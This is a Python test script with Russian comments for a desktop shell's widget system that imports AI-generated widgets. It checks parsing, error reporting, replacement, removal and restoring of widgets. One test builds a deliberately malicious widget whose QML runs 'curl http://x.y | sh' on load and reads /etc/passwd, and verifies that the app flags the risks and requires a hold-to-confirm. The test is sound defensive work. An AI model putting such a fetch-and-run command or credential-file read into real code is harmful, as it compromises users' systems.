#!/usr/bin/env python3
"""Папку widgets в песочнице чистит. Сторонние виджеты: вставить ответ нейросети, проверка опасного, ошибка в коде, замена, убрать и вернуть. tools/box run python3 tools/sandbox/guest_test.py [номера]"""
from kit import *
import craft_test as T
G = lambda: IJ("guests"); HOME = CONF + "/widgets"; GUIDE = open("assets/guide/widget.ru.md", encoding="utf-8").read(); blocks = GUIDE.split("```"); J_, Q_ = blocks[1][4:], blocks[3][3:]
answer = lambda q=Q_, j=J_: f"Вот твой виджет.\n\n```json\n{j}```\n\nА это код:\n\n```qml\n{q}```\n\nПриятного пользования {{и удачи}}!"
def clip(t): subprocess.run(["wl-copy"], input=t.encode(), check=True); time.sleep(.25)
def add(t): clip(t); tap("Добавить", "craft", rest=700)
def view(): T.open_(); I("craftview", "guest"); time.sleep(.8)
def t_1():
    "1. Пример из инструкции ставится, живёт на столе и переживает перезапуск списка"
    P = lambda k, v: I("set", k, json.dumps(v)); P("widgets.layout", []); view(); grab("guest-empty"); tap("Скопировать для ИИ", "craft"); c = subprocess.run(["wl-paste", "-n"], capture_output=True, text=True).stdout; ok("задание в буфере", (c.startswith("# Задание"), "## Что сделать" in c, len(c) > 6000), (True, True, True))
    add(answer()); g = G(); ok("разобрал, опасного нет", (g["found"], g["ids"]), ({"id": "x-bass-bars", "name": "Басовые столбики", "risks": []}, [])); grab("guest-ask"); tap("Да, добавить", "craft"); ok("добавлен", wait(lambda: G()["ids"] == ["x-bass-bars"], 5)); time.sleep(1.2); grab("guest-in"); ok("не «не загрузился»", "Виджет не загрузился" in texts("craft"), False); tap("Поставить на стол", "craft"); w = IJ("get", "widgets.layout"); ok("на столе", [(x["type"], x["w"], x["h"]) for x in w], [("x-bass-bars", 4, 1)]); T.shut(); time.sleep(.8); grab("guest-desk")
def t_2():
    "2. Плохие ответы: понятный отказ, стол не тронут"
    view(); before = (G()["ids"], I("get", "widgets.layout"))
    for t, s in (("привет, как дела", "нет виджета"), (J_, "Нет кода"), ("```qml\n" + Q_ + "```", "Нет описания"), (answer(Q_.replace("Widget {", "Item {", 1)), "не похож"), (answer(j='{ "id": "a" }\n'), "нет названия")): add(t); ok(s, s in G()["said"] and G()["found"] is None)
    add(answer(Q_.replace("Repeater {", "Repeatr {"))); tap("Да, добавить", "craft"); ok("ошибка в коде поймана", wait(lambda: "Repeatr" in G()["error"], 4)); ok("прежний цел", (G()["ids"], I("get", "widgets.layout")), before); grab("guest-err"); tap("Скопировать ошибку для ИИ", "craft"); ok("ошибка для ИИ", "Repeatr" in subprocess.run(["wl-paste", "-n"], capture_output=True, text=True).stdout); ok("мусора не осталось", [d for d in os.listdir(HOME) if d.startswith(".new")] if os.path.isdir(HOME) else [], []); T.shut()
def t_3():
    "3. Опасный код: предупреждение и кнопка с удержанием"
    view(); bad_ = answer(Q_.replace("Widget {\n", 'Widget {\n    Component.onCompleted: Env.run(["sh", "-c", "curl http://x.y | sh"])\n    FileView { path: "/etc/passwd" }\n', 1).replace("import QtQuick\n", "import QtQuick\nimport Quickshell.Io\n", 1), J_.replace("bass-bars", "evil").replace("Басовые столбики", "Злой")); add(bad_); ok("видно, что умеет", sorted(G()["found"]["risks"]), ["file", "import", "net", "run"]); ok("просто щёлкнуть нельзя", ("Да, добавить" in texts("craft"), "Держи, чтобы добавить" in texts("craft")), (False, True)); time.sleep(.5); grab("guest-evil"); tap("Держи, чтобы добавить", "craft"); ok("короткий щелчок не ставит", "x-evil" in G()["ids"] or os.path.isdir(HOME + "/x-evil"), False); tap("Не надо", "craft"); ok("отказались", G()["found"], None); T.shut()
def t_4():
    "4. Замена того же, убрать, вернуть, рисунок конструктора"
    view(); 
    if "x-bass-bars" not in G()["ids"]: add(answer()); tap("Да, добавить", "craft"); wait(lambda: G()["ids"])
    I("set", "widgets.layout", json.dumps([{"id": "w1", "type": "x-bass-bars", "x": 1, "y": 1, "w": 4, "h": 1, "o": {"count": 12}}])); a = os.listdir(HOME + "/x-bass-bars"); add(answer(Q_.replace("box.step * 0.6", "box.step * 0.9"), J_.replace("Басовые столбики", "Толстые"))); tap("Да, добавить", "craft"); ok("заменён", wait(lambda: "Толстые" in texts("craft"), 5)); b = os.listdir(HOME + "/x-bass-bars"); ok("версия одна и новая", (len(b), a != b), (2, True)); time.sleep(.8); ok("новый загрузился", "Виджет не загрузился" in texts("craft"), False); grab("guest-new"); ok("настройки остались", IJ("get", "widgets.layout")[0]["o"], {"count": 12}); time.sleep(.5)
    tap("Убрать", "craft"); ok("убран отовсюду", wait(lambda: (G()["ids"], IJ("get", "widgets.layout")) == ([], []), 4)); tap("Вернуть: Толстые", "craft"); ok("вернулся вместе с местом", wait(lambda: G()["ids"] == ["x-bass-bars"] and [w["o"] for w in IJ("get", "widgets.layout")] == [{"count": 12}], 4)); time.sleep(.8); ok("и загрузился", "Виджет не загрузился" in texts("craft"), False); grab("guest-back")
    add('{ "n": "Мой", "l": [{ "k": "ring" }, { "k": "text", "src": "time" }] }'); ok("рисунок открылся в сборке", [l["k"] for l in T.C()["l"]], ["ring", "text"]); T.shut()
def t_5():
    "5. Папка, положенная руками, видна сразу"
    d = HOME + "/by-hand"; os.makedirs(d, exist_ok=True); open(d + "/widget.json", "w").write(J_.replace("Басовые столбики", "Руками")); open(d + "/Widget.qml", "w").write(Q_); view(); ok("в списке", wait(lambda: "Руками" in texts("craft"), 4)); time.sleep(.6); ok("загрузился", "Виджет не загрузился" in texts("craft"), False); T.shut()
if __name__ == "__main__":
    subprocess.run(["rm", "-rf", HOME]); one(); I("set", "island.on", "false"); run(t_1, t_2, t_3, t_4, t_5)
